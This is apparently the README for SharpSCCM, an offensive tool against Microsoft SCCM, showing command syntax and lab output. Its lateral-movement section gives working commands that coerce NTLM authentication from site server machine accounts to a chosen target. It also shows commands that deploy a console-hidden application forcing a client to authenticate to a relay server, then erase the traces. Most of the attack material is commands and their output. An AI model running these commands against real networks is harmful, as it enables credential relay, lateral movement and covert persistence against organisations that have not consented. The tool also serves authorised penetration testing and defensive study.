# Command Line
`SharpSCCM.exe <server> <sitecode> [command] [options]`

All commands and subcommands have a help page that is automatically generated using the System.CommandLine library. Help pages can be accessed by entering any SharpSCCM command followed by `-h`, `--help`, `/h`, `/?`, or `-?`. Required positional arguments are shown within angle brackets and options are shown within square brackets. SharpSCCM supports command line tab completion with dotnet-suggest. For more information, see https://github.com/dotnet/command-line-api/blob/main/docs/Features-overview.md.

### Required Arguments
The `server` and `sitecode` arguments **must** be supplied, except when running the `local` subcommand.
```
  <server>    The FQDN or NetBIOS name of the Configuration Manager server to connect to
  <sitecode>  The site code of the Configuration Manager server (e.g., PS1)
```

# Subcommands
```
  add     A group of commands that add objects to other objects (e.g., add device to collection)
  get     A group of commands that query certain objects and display their contents
  invoke  A group of commands that execute actions on the server
  local   A group of commands to interact with the local workstation/server
  new     A group of commands that create new objects on the server
  remove  A group of commands that deletes objects from the server
```

# Examples
### Gather Info from SCCM Clients
Get the primary Management Point and Site Code for the local host (needed to run additional commands against the server)

 &nbsp; &nbsp;`SharpSCCM.exe local siteinfo`

```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe local siteinfo  
[+] Connecting to \\localhost\root\ccm  
[+] Executing WQL query: SELECT Name,CurrentManagementPoint FROM SMS_Authority  
-----------------------------------  
SMS_Authority  
-----------------------------------  
CurrentManagementPoint: atlas.aperture.sci  
Name: SMS:PS1  
-----------------------------------  
```

### Credential Gathering

### Lateral Movement
Coerce NTLM authentication from the SCCM site client push installation and management point machine account to the specified target

Requirements:
- Medium integrity context (i.e., any user account) on a Windows SCCM client

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-push -t <target>`

```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe atlas ps1 invoke client-push -t 192.168.57.130
[+] Discovering local properties for client registration request
[+] Modifying client registration request properties
  ClientFqdn: 192.168.57.130
  NetBiosName: 192.168.57.130
  SiteCode: ps1

[+] Registration Request Body:
<...snip...>
[+] Sending HTTP registration request to atlas:80
[+] Received unique GUID for new device: GUID:19B65F3B-AAD8-41C1-B4BE-E6917FA0B8BE
[+] Discovering local properties for DDR inventory report
[+] Modifying DDR and inventory report properties
[+] Discovered PlatformID: Microsoft Windows NT Server 10.0
[+] Modified PlatformID: Microsoft Windows NT Workstation 2010.0
[+] DDR Body:
<...snip...>
[+] Inventory Report Body:
<...snip...>
[+] Sending DDR from GUID:19B65F3B-AAD8-41C1-B4BE-E6917FA0B8BE to MP_DdrEndpoint endpoint on atlas:ps1 and requesting client installation on 192.168.57.130
```

Request NTLM authentication from the logged on user or machine account for an SCCM client

Requirements:
- SCCM Full Administrator context

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-auth -d <device_name> -r <relay_server_ip>`

```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe atlas ps1 invoke client-auth -d "GLADOS" -r 192.168.57.130
[+] Connecting to \\atlas\root\SMS\site_ps1
[+] Creating new device collection: Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Adding GLADOS to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Added GLADOS to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Waiting 15s for collection to populate
[+] Creating new application: Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Updated application to hide it from the Configuration Manager console
[+] Updated application to run in the context of the logged on user
[+] Creating new deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Found 1 applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Found 1 collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Waiting 30s for new deployment to become available
[+] Forcing all members of Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137 to check for updates and execute any new applications available
[+] Waiting 1m for NTLM authentication
[+] Cleaning up
[+] Found deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Deleted deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Found 1 applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Deleted all applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Found 1 collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Deleted all collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Done!
```

